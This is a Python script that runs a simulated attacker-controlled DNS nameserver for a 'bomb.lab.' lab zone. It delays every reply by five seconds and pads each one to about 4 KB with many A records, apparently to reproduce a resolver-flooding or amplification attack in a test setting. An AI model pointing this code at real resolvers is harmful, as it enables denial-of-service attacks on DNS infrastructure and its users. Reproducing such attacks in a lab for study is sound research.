#!/usr/bin/env python3
"""
nameserver_delay.py
Simulates an attacker-controlled authoritative nameserver.
Fixed version that correctly parses the DNS question section.
"""

import socket
import struct
import threading
import time
import logging

logging.basicConfig(
    level=logging.INFO,
    format="[NS-DELAY %(asctime)s] %(message)s",
    datefmt="%H:%M:%S"
)

# â”€â”€ Configuration â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
LISTEN_ADDR   = "127.0.0.1"
LISTEN_PORT   = 5353
HOLD_SECONDS  = 5.0
TARGET_RESPONSE_BYTES = 4096
ZONE = b"bomb.lab."

def get_question_section(data: bytes) -> bytes:
    """
    Parses the DNS query to extract ONLY the question section.
    """
    if len(data) < 12:
        return b""
    
    ptr = 12
    # Skip QNAME
    while ptr < len(data):
        label_len = data[ptr]
        if label_len == 0:
            ptr += 1
            break
        if (label_len & 0xC0) == 0xC0: # Pointer (shouldn't happen in query QNAME usually but still)
            ptr += 2
            break
        ptr += label_len + 1
    
    # QTYPE (2 bytes) + QCLASS (2 bytes)
    return data[12:ptr+4]

def build_large_dns_response(query_data: bytes) -> bytes:
    if len(query_data) < 12:
        return b""

    txid = query_data[:2]
    flags = struct.pack("!H", 0x8580) # QR, AA, RD, RA
    
    question = get_question_section(query_data)
    if not question:
        return b""
        
    qdcount = struct.pack("!H", 1)
    
    # Fill answer section
    # Each A record: name_ptr(2) + type(2) + class(2) + ttl(4) + rdlen(2) + rdata(4) = 16 bytes
    num_answers = (TARGET_RESPONSE_BYTES - 12 - len(question) - 11) // 16
    num_answers = max(0, min(num_answers, 200))
    
    ancount = struct.pack("!H", num_answers)
    nscount = struct.pack("!H", 0)
    arcount = struct.pack("!H", 1) # 1 OPT record

    header = txid + flags + qdcount + ancount + nscount + arcount
    
    answer_section = b""
    for i in range(num_answers):
        # Name pointer back to question at offset 12
        answer_section += b"\xc0\x0c"
        # Type A, Class IN, TTL 60, RDLENGTH 4, IP 10.30.0.x
        answer_section += struct.pack("!HHIH", 1, 1, 60, 4)
        answer_section += struct.pack("!BBBB", 10, 30, 0, i % 256)
        
    # Add OPT RR for EDNS0
    opt_rr = b"\x00" + struct.pack("!HHIH", 41, 4096, 0, 0)
    
    response = header + question + answer_section + opt_rr
    return response

def handle_query(sock: socket.socket, data: bytes, addr: tuple) -> None:
    logging.info(f"[ACCUMULATE] Query from {addr} â€” holding for {HOLD_SECONDS}s")
    time.sleep(HOLD_SECONDS)
    response = build_large_dns_response(data)
    if response:
        sock.sendto(response, addr)
        logging.info(f"[CONCENTRATE] Released {len(response)}-byte response to {addr}")

def main():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((LISTEN_ADDR, LISTEN_PORT))
    logging.info(f"Fixed delay nameserver listening on {LISTEN_ADDR}:{LISTEN_PORT}")
    while True:
        try:
            data, addr = sock.recvfrom(65535)
            threading.Thread(target=handle_query, args=(sock, data, addr), daemon=True).start()
        except Exception as e:
            logging.error(f"Error: {e}")

if __name__ == "__main__":
    main()
